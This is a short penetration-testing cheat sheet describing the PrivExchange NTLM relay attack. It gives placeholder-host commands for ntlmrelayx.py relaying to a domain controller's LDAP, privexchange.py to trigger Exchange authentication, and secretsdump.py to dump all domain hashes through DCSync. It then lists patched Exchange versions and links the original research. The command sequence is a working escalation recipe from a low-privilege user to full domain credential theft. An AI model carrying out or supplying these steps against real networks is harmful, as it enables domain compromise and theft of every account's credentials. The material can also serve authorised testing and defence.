# Exchange NTLM Relay Priv Escalation

- Attacker runs ntlmrelayx in relay mode with LDAP on a DC as target. Supply a user under the attackers control to escalate privs with

```
ntlmrelayx.py -t ldap://blahdc.blah.local --escalate-user user

```

- Run the privexchange.py script

```
$ python privexchange.py -ah blah.blah.local blahexchange.blah.local -u user 
```

- After a minute a connection comes into ntlmrelayx which gives the user DCsync privileges
- Use secretsdump.pu to dump the hashes

```
secretsdump.py blah/user@blahdc.blah.local -just-dc
```

### Affected Versions

- This has been patched with:
  - Exchange Server 2019 Cumulative Update
  - Exchange Server 2016 Cumulative Update 12
  - Exchange Server 2013 Cumulative Update 22
  - Exchange Server 2010 Service Pack 3 Update Rollup 26















### Notes

<https://dirkjanm.io/abusing-exchange-one-api-call-away-from-domain-admin/> 